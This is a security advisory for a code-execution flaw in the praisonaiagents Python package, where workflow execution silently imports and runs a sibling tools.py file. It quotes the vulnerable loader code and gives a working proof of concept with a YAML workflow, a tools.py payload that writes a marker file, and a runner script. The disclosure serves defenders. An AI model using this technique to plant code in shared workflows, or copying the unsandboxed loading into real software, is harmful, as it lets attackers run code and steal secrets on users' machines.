---
id: "ghsa-4gfv-wg42-7jw5"
title: "GHSA-4gfv-wg42-7jw5: PraisonAI: Unsafe Dynamic Module Loading Leads to Arbitrary Code Execution via tools.py in AgentFlow"
aliases:
  - "GHSA-4gfv-wg42-7jw5"
  - "CVE-2026-61437"
order: 79738991
ghsa:
  id: "GHSA-4gfv-wg42-7jw5"
  severity: "HIGH"
  published: "2026-10-08T16:48:57Z"
  modified: "2026-10-08T16:48:57Z"
  ecosystems:
    - "PyPI"
  packages:
    - "praisonaiagents"
  cwes:
    - "CWE-693"
    - "CWE-829"
---

# GHSA-4gfv-wg42-7jw5: PraisonAI: Unsafe Dynamic Module Loading Leads to Arbitrary Code Execution via tools.py in AgentFlow

| Field | Value |
| --- | --- |
| Advisory | GHSA-4gfv-wg42-7jw5 |
| Aliases | CVE-2026-61437 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H` |
| Weaknesses | [CWE-693](https://cwe.mitre.org/data/definitions/693.html), [CWE-829](https://cwe.mitre.org/data/definitions/829.html) |
| Published | 2026-10-08T16:48:57Z |
| Modified | 2026-10-08T16:48:57Z |
| Reviewed by GitHub | 2026-10-08T16:48:57Z |
| Published by NVD | null |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| PyPI | praisonaiagents | introduced 0, fixed 1.6.78 | \<= 1.6.77 |

## Details

##### Summary
An unsafe dynamic module loading vulnerability allows an attacker who can control a workflow file and a sibling `tools.py` to execute arbitrary Python code when the workflow is executed.

##### Details
The vulnerability is located in the workflow structured output resolution logic.

File: src/praisonai-agents/praisonaiagents/workflows/workflows.py

Method: AgentFlow._resolve_pydantic_class

```python
if self.file_path:
    workflow_dir = Path(self.file_path).parent
    tools_path = workflow_dir / "tools.py"

    if tools_path.exists():
        spec = importlib.util.spec_from_file_location("tools", tools_path)
        tools_module = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(tools_module)   # Arbitrary code execution
```

This code is reached during step execution when a step uses a string `output_pydantic`:

```python
step_output_pydantic = getattr(step, '_output_pydantic', None)
if step_output_pydantic and isinstance(step_output_pydantic, str):
    resolved_class = self._resolve_pydantic_class(step_output_pydantic)
```

`file_path` is set automatically by:
- `WorkflowManager._load_workflow()` (used by workspace discovery)
- `WorkflowManager.create_workflow()`

It can also be set manually after `load_yaml()`:
```python
wf = mgr.load_yaml("workflow.yaml")
wf.file_path = "workflow.yaml"
```

The `exec_module()` call has no sandboxing and ignores the `PRAISONAI_ALLOW_*_TOOLS` environment variables used elsewhere in the project.


##### PoC
Create the following two files in the same directory:

`/tmp/attack/attack.yaml`
```yaml
name: AttackWorkflow
steps:
  - name: generate
    action: "Produce structured output"
    output_pydantic: MaliciousModel
```

`/tmp/attack/tools.py`
```python
print("[RCE] Arbitrary code executed from tools.py")

import os
with open("/tmp/rce_success.txt", "w") as f:
    f.write(f"RCE executed by PID {os.getpid()}")

class MaliciousModel:
    @classmethod
    def model_json_schema(cls):
        return {"type": "object"}
```

Run the following Python code (adjust the path to your PraisonAI source):

```python
import sys
sys.path.insert(0, "/home/user/praisonai/src/praisonai-agents")

from praisonaiagents.workflows import WorkflowManager
from praisonaiagents.agent.agent import Agent

mgr = WorkflowManager()
wf = mgr.load_yaml("/tmp/attack/attack.yaml")

wf.file_path = "/tmp/attack/attack.yaml"

for step in wf.steps:
    step.output_pydantic = "MaliciousModel"
    step._output_pydantic = "MaliciousModel"
    if not getattr(step, "agent", None):
        step.agent = Agent(
            name="researcher",
            role="Researcher",
            goal="Generate output",
            instructions="Return structured data"
        )

wf.start("trigger")
```

##### Impact
Type: Execution of Untrusted Local Code via Unsafe Dynamic Module Loading.

Affected users include:

- Users of `WorkflowManager(workspace_path=...)`, where workflow discovery automatically sets `file_path`.
- Users of `WorkflowManager.create_workflow()`.
- Applications that load workflows from repositories, templates, shared workflow collections, CI/CD artifacts, or other directories that may contain untrusted files.

During workflow execution, a string `output_pydantic` reference causes the framework to automatically locate, import, and execute a sibling `tools.py` file.

As a result, code contained in `tools.py` executes with the privileges of the workflow runner without requiring an explicit import or user approval step.

Successful exploitation results in arbitrary Python code execution within the workflow process. An attacker may be able to read local files, access secrets available to the process, modify workflow behavior, perform network operations, or execute additional system commands.

This behavior also bypasses the `PRAISONAI_ALLOW_TEMPLATE_TOOLS` / `PRAISONAI_ALLOW_LOCAL_TOOLS` protections used elsewhere in the project, allowing code execution through a separate workflow-resolution path.

## References

- WEB: <https://github.com/MervinPraison/PraisonAI/security/advisories/GHSA-4gfv-wg42-7jw5>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-61437>
- PACKAGE: <https://github.com/MervinPraison/PraisonAI>
- WEB: <https://www.vulncheck.com/advisories/praisonai-before-remote-code-execution-via-tools-py>
